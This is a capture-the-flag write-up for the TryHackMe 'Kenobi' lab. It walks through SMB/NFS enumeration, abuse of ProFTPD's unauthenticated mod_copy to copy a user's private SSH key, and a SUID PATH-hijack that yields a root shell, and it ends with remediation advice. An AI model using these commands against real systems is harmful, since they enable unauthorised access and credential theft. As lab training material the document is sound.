# TryHackMe: Kenobi

| Field | Details |
|---|---|
| **Platform** | [TryHackMe](https://tryhackme.com/room/kenobi) |
| **Author** | obskurus ([tryhackme.com/p/obskurus](https://tryhackme.com/p/obskurus)) |
| **Difficulty** | Easy |
| **OS** | Linux (Ubuntu) |
| **Topics** | SMB & NFS Enumeration, ProFTPD `mod_copy` (`SITE CPFR`/`CPTO`), SUID `PATH` Hijacking |
| **Tools** | `nmap`, `smbclient`, `mount` (`nfs`), `netcat`, `strings`, `ssh` |

---

## Table of Contents
1. [Reconnaissance](#1-reconnaissance)
2. [Samba (SMB) Enumeration](#2-samba-smb-enumeration)
3. [NFS Enumeration & Mounting `/var`](#3-nfs-enumeration--mounting-var)
4. [Exploiting ProFTPD 1.3.5 (`mod_copy`)](#4-exploiting-proftpd-135-mod_copy)
5. [Privilege Escalation: SUID `PATH` Hijacking (`/usr/bin/menu`)](#5-privilege-escalation-suid-path-hijacking-usrbinmenu)
6. [Remediation & Defensive Notes](#6-remediation--defensive-notes)

---

## 1. Reconnaissance

Scan `<TARGET_IP>` to map open services:

```bash
nmap -sC -sV -T4 -oN kenobi.nmap <TARGET_IP>
```

### Discovered Services

| Port | State | Service | Version / Notes |
|---|---|---|---|
| `21/tcp` | Open | FTP | `ProFTPD 1.3.5` |
| `22/tcp` | Open | SSH | `OpenSSH 7.2p2` |
| `80/tcp` | Open | HTTP | `Apache httpd 2.4.18` |
| `111/tcp` | Open | RPCbind | `2-4` (RPC #100000) |
| `139/tcp` | Open | NetBIOS-SSN | Samba `smbd 3.X - 4.X` |
| `445/tcp` | Open | Microsoft-DS | Samba `smbd 4.3.11-Ubuntu` |
| `2049/tcp` | Open | NFS | `2-4` (RPC #100003) |

---

## 2. Samba (SMB) Enumeration

Enumerate available SMB shares with Nmap NSE scripts:

```bash
nmap -p 445 --script=smb-enum-shares.nse,smb-enum-users.nse <TARGET_IP>
```

This reveals an **`anonymous`** share. Connect to it with `smbclient` and inspect `log.txt`:

```bash
smbclient //<TARGET_IP>/anonymous
```

```text
smb: \> ls
smb: \> get log.txt
```

Inspecting `log.txt` reveals two critical details:
1. An SSH key pair was generated for user `kenobi` (`/home/kenobi/.ssh/id_rsa`).
2. Details about the ProFTPD server configuration (`ProFTPD 1.3.5`).

---

## 3. NFS Enumeration & Mounting `/var`

Check exported NFS shares via `rpcbind` (`111`):

```bash
nmap -p 111 --script=nfs-ls,nfs-statfs,nfs-showmount <TARGET_IP>
```

The output shows that **`/var`** is exported and mountable. Mount it locally to inspect its contents:

```bash
mkdir -p /mnt/kenobiNFS
sudo mount -t nfs <TARGET_IP>:/var /mnt/kenobiNFS
ls -la /mnt/kenobiNFS
```

Because `/var` (including `/var/tmp`) is readable from our mounted NFS share, any file copied into `/var/tmp` on the target can be retrieved directly from `/mnt/kenobiNFS/tmp`.

---

## 4. Exploiting ProFTPD 1.3.5 (`mod_copy`)

**ProFTPD 1.3.5** includes `mod_copy`, which exposes `SITE CPFR` (Copy From) and `SITE CPTO` (Copy To) commands without authentication—allowing arbitrary server-side file copies.

1. Connect to FTP (`21`) via `netcat` and copy Kenobi's private SSH key into `/var/tmp`:

```bash
nc <TARGET_IP> 21
```

```text
SITE CPFR /home/kenobi/.ssh/id_rsa
SITE CPTO /var/tmp/id_rsa
```

2. Copy the key from the mounted NFS share, fix permissions, and log in over SSH as `kenobi`:

```bash
cp /mnt/kenobiNFS/tmp/id_rsa .
chmod 600 id_rsa
ssh -i id_rsa kenobi@<TARGET_IP>
```

3. Retrieve `user.txt`:

```bash
cat /home/kenobi/user.txt
```

```text
[Redacted: user.txt]
```

---

## 5. Privilege Escalation: SUID `PATH` Hijacking (`/usr/bin/menu`)

Search for SUID binaries owned by `root`:

```bash
find / -perm -u=s -type f 2>/dev/null
```

An unfamiliar custom binary appears: **`/usr/bin/menu`**. Inspect readable strings inside it:

```bash
strings /usr/bin/menu
```

The binary executes `curl -I localhost`, `uname -r`, and `ifconfig` **without absolute paths** (calling `curl` instead of `/usr/bin/curl`). Because `PATH` is searched left-to-right and `/usr/bin/menu` runs with `root` effective UID, we can hijack `curl`:

```bash
cd /tmp
echo "/bin/sh" > curl
chmod 777 curl
export PATH=/tmp:$PATH
/usr/bin/menu
```

Select option **`1` (`status check`)**, which invokes our fake `curl` script and drops an interactive `root` shell:

```bash
id
# uid=1000(kenobi) gid=1000(kenobi) euid=0(root) ...
cat /root/root.txt
```

```text
[Redacted: root.txt]
```

---

## 6. Remediation & Defensive Notes

* **Disable or Patch `mod_copy` in ProFTPD:** Upgrade ProFTPD beyond `1.3.5` and disable `mod_copy` if server-side unauthenticated file copying isn't required.
* **Restrict NFS & SMB Exports:** Never export broad system directories like `/var` to unrestricted hosts (`*`), and disable anonymous SMB access to sensitive operational logs (`log.txt`).
* **Use Absolute Paths in Privileged Binaries:** Custom binaries—especially SUID executables—must invoke system commands with full paths (`/usr/bin/curl`) and sanitize environment variables (`PATH`).
